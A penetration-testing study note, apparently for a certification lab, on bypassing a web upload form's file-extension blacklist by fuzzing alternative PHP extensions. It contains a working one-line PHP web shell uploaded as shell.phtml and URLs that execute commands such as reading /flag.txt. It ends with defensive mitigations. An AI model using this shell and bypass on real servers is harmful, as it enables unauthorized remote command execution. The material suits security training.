---
tags:
  - cpts
  - penetration-testing
  - "Blacklist Filters"
date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Blacklist Filters

> **🎯 Objective:** Bypass server-side blacklist validation that blocks specific file extensions

---

## 📋 Overview

In this section, we explore how to bypass server-side blacklisting of file extensions in web applications. The objective is to understand the weaknesses of such security controls and learn techniques for exploiting them.

**Key Concepts:**
- Blacklist-based validation
- Whitelist-based validation
- File type fuzzing
- Bypassing case sensitivity

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Test basic PHP upload
filename="shell.php" → "Extension not allowed"

# Confirms blacklist filtering is in place
```

### Service-Specific Enumeration
```bash
# Use Burp Intruder with PHP extensions wordlist
# Look for responses different from "Extension not allowed"
# Identify allowed extensions: .phtml, .php3, .php4, .php5, .inc
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Incomplete blacklist of file extensions | Allows upload of dangerous files | High |
| Case sensitivity issues in validation logic | Bypasses lowercase checks | Medium |
| Limited scope of allowed file types | Fails to cover all executable extensions | Low |

### Misconfiguration Checklist
- [ ] Incomplete list of disallowed file extensions
- [ ] Lack of case sensitivity handling
- [ ] No content-type checking

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Extension Fuzzing
```bash
# Use Burp Intruder with PHP extensions wordlist
# Look for responses different from "Extension not allowed"
# Identify allowed extensions: .phtml, .php3, .php4, .php5, .inc
```

### Attack Vector 2: Testing Allowed Extensions
```http
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="uploadFile"; filename="shell.phtml"
Content-Type: image/png

<?php system(\$_REQUEST['cmd']); ?>
----boundary--
```

### Attack Vector 3: Execute Commands
```bash
# Access uploaded file
http://SERVER_IP:PORT/profile_images/shell.phtml?cmd=id

# Read flag
http://SERVER_IP:PORT/profile_images/shell.phtml?cmd=cat /flag.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Navigate to uploaded file and execute commands
http://SERVER_IP:PORT/profile_images/shell.phtml?cmd=id
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Blacklist Filters
├── Initial Reconnaissance
│   └── Test basic PHP upload
└── Service-Specific Enumeration
    ├── Use Burp Intruder with PHP extensions wordlist
    └── Identify allowed extensions: .phtml, .php3, .php4, .php5, .inc
```

> [!SUCCESS] Blacklist Filters Rule of Thumb
> Always test for case sensitivity and common alternative file extensions.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Incomplete blacklist validation | Monitor logs for unexpected file uploads | Implement comprehensive whitelist-based validation |
| Case sensitivity issues | Check server-side code for proper handling of case sensitivity | Ensure validation logic is case-insensitive |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Blacklist validation can be bypassed by testing alternative file extensions.
> 2. Always implement comprehensive whitelist-based validation to prevent uploads of dangerous files.
> 3. Check for case sensitivity issues in server-side code.

---

## 🔗 Related Topics

- [[Whitelist Filters]]
- [[File Upload Vulnerabilities]]
- [[Server-Side Request Forgery]]

---

## 🧪 Practice

- [ ] HTB Room: Basic Blacklist Bypass
- [ ] CTF Challenge: File Extension Fuzzing
- [ ] Reproduce exploit manually without tools